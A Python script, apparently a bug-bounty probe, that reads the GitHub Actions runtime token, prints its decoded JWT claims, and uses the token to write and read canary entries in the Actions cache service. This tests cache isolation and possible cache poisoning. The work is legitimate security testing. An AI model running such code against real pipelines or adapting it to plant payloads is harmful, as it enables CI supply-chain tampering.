import os, json, base64, hashlib, urllib.request, urllib.error

def b64d(s):
    s = s + '=' * (-len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(s))

tok = os.environ.get('ACTIONS_RUNTIME_TOKEN', '')
print("HAS_TOKEN", bool(tok), "LEN", len(tok))
payload = {}
if tok:
    parts = tok.split('.')
    payload = b64d(parts[1])
    print("JWT_PAYLOAD", json.dumps(payload))
    print("SCP", payload.get('scp', ''))

MODE = os.environ.get('MODE', 'probe')
KEY = os.environ.get('CACHE_KEY', 'bbtest-key')
VERSION = os.environ.get('CACHE_VERSION', 'v1')
CANARY = os.environ.get('CANARY', 'bbtest-canary').encode()
RESULTS = os.environ.get('ACTIONS_RESULTS_URL', '').rstrip('/')
print("MODE", MODE, "KEY", KEY, "VERSION", VERSION, "RESULTS", RESULTS,
      "SHA256_CANARY", hashlib.sha256(CANARY).hexdigest(), "LEN_CANARY", len(CANARY))
print("GITHUB_RUN_ID", os.environ.get('GITHUB_RUN_ID'), "GITHUB_JOB", os.environ.get('GITHUB_JOB'),
      "REPO", os.environ.get('GITHUB_REPOSITORY'), "REF", os.environ.get('GITHUB_REF'))

def twirp(method, body):
    url = RESULTS + '/twirp/github.actions.results.api.v1.CacheService/' + method
    data = json.dumps(body).encode()
    req = urllib.request.Request(url, data=data, method='POST', headers={
        'Authorization': 'Bearer ' + tok,
        'Content-Type': 'application/json',
    })
    try:
        with urllib.request.urlopen(req, timeout=90) as r:
            txt = r.read().decode(errors='replace')
            print("TWIRP", method, r.status, txt)
            return r.status, txt
    except urllib.error.HTTPError as e:
        txt = e.read().decode(errors='replace')
        print("TWIRP", method, e.code, txt)
        return e.code, txt
    except Exception as e:
        print("TWIRP", method, "EXC", repr(e))
        return 0, ''

def http_get(url, headers=None):
    req = urllib.request.Request(url, method='GET', headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=120) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

if MODE == 'seed' and tok and RESULTS:
    st, txt = twirp('CreateCacheEntry', {'key': KEY, 'version': VERSION})
    if st == 200:
        j = json.loads(txt)
        url = j.get('signed_upload_url') or j.get('signedUploadUrl')
        print("UPLOAD_URL_LEN", len(url or ''))
        put = urllib.request.Request(url, data=CANARY, method='PUT', headers={
            'x-ms-blob-type': 'BlockBlob',
            'x-ms-version': '2020-10-02',
            'Content-Type': 'application/octet-stream',
        })
        try:
            with urllib.request.urlopen(put, timeout=120) as r:
                print("UPLOAD", r.status, r.read().decode(errors='replace')[:200])
        except urllib.error.HTTPError as e:
            print("UPLOAD_ERR", e.code, e.read().decode(errors='replace')[:500])
        st2, txt2 = twirp('FinalizeCacheEntryUpload', {'key': KEY, 'version': VERSION, 'size_bytes': str(len(CANARY))})
        print("FINALIZE_STATUS", st2)
    rd = {'key': KEY, 'restore_keys': [], 'version': VERSION}
    st3, txt3 = twirp('GetCacheEntryDownloadURL', rd)
    if st3 == 200:
        j3 = json.loads(txt3)
        print("GET_OK", j3.get('ok'), "MATCHED_KEY", j3.get('matched_key'))
        dl = j3.get('signed_download_url') or j3.get('signedDownloadUrl')
        if dl:
            gs, gb = http_get(dl)
            print("DOWNLOAD", gs, "len", len(gb), "sha256", hashlib.sha256(gb).hexdigest(),
                  "matches_canary", hashlib.sha256(gb).hexdigest() == hashlib.sha256(CANARY).hexdigest(),
                  "body", gb[:200])
elif MODE == 'read' and tok and RESULTS:
    st, txt = twirp('GetCacheEntryDownloadURL', {'key': KEY, 'restore_keys': [], 'version': VERSION})
    if st == 200:
        j = json.loads(txt)
        print("GET_OK", j.get('ok'), "MATCHED_KEY", j.get('matched_key'))
        dl = j.get('signed_download_url') or j.get('signedDownloadUrl')
        if dl:
            gs, gb = http_get(dl)
            print("DOWNLOAD", gs, "len", len(gb), "sha256", hashlib.sha256(gb).hexdigest(),
                  "matches_canary", hashlib.sha256(gb).hexdigest() == hashlib.sha256(CANARY).hexdigest(),
                  "body", gb[:200])
else:
    print("no token or results url; skipping twirp")
